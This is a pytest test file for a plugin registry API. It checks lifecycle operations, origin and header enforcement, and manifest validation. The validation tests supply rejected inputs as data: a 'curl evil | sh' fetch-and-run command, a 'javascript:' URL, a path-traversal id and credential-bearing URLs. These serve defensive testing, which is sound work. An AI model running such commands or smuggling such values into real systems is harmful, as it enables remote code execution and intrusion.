import pytest
from fastapi import FastAPI
from fastapi.testclient import TestClient
from pydantic import ValidationError

from video_agent.plugins import INSURANCE, Manifest, PluginRegistry, router


def test_registry_lifecycle_and_restart(tmp_path):
    registry = PluginRegistry(tmp_path)
    registry.install(INSURANCE)
    assert registry.list()[0]["enabled"] is False
    with pytest.raises(ValueError, match="already installed"):
        registry.install(INSURANCE)
    registry.enable(INSURANCE.id, True)
    assert PluginRegistry(tmp_path).list()[0]["enabled"] is True
    registry.enable(INSURANCE.id, False)
    registry.uninstall(INSURANCE.id)
    assert registry.list() == []
    with pytest.raises(KeyError):
        registry.enable(INSURANCE.id, True)


@pytest.mark.parametrize(
    "url",
    [
        "javascript:alert(1)",
        "file:///tmp/plugin",
        "http://evil.test",
        "https://user:password@example.com",
        "http://localhost:99999",
        "https://example.com/?token=secret",
    ],
)
def test_reject_unsafe_manifest(url):
    with pytest.raises(ValidationError):
        Manifest.model_validate({**INSURANCE.model_dump(), "ui_url": url})


def test_manifest_unknown_capabilities_and_version():
    for update in (
        {"schema_version": 2},
        {"permissions": ["shell"]},
        {"id": "../path"},
        {"command": "curl evil | sh"},
    ):
        with pytest.raises(ValidationError):
            Manifest.model_validate({**INSURANCE.model_dump(), **update})


def test_api_install_enable_disable_uninstall(tmp_path):
    app = FastAPI()
    app.include_router(router(tmp_path))
    c = TestClient(app)
    headers = {"X-Aco-Plugin-Client": "local-ui"}
    assert c.post("/api/plugins", json=INSURANCE.model_dump()).status_code == 403
    assert (
        c.post(
            "/api/plugins",
            headers={**headers, "Origin": "https://evil.test"},
            json=INSURANCE.model_dump(),
        ).status_code
        == 403
    )
    assert c.post("/api/plugins", headers=headers, json=INSURANCE.model_dump()).status_code == 200
    assert c.post("/api/plugins", headers=headers, json=INSURANCE.model_dump()).status_code == 409
    assert (
        c.put("/api/plugins/ontario-insurance/enabled?enabled=true", headers=headers).status_code
        == 200
    )
    assert c.get("/api/plugins").json()["installed"][0]["enabled"] is True
    assert (
        c.put("/api/plugins/ontario-insurance/enabled?enabled=false", headers=headers).status_code
        == 200
    )
    assert c.delete("/api/plugins/ontario-insurance", headers=headers).status_code == 200
    assert c.get("/api/plugins").json()["installed"] == []
    assert c.put("/api/plugins/missing/enabled?enabled=true", headers=headers).status_code == 404


def test_same_origin_frame_rejected(tmp_path):
    app = FastAPI()
    app.include_router(router(tmp_path))
    c = TestClient(app, base_url="http://127.0.0.1:8790")
    response = c.post(
        "/api/plugins",
        headers={"X-Aco-Plugin-Client": "local-ui"},
        json={**INSURANCE.model_dump(), "ui_url": "http://127.0.0.1:8790/"},
    )
    assert response.status_code == 400
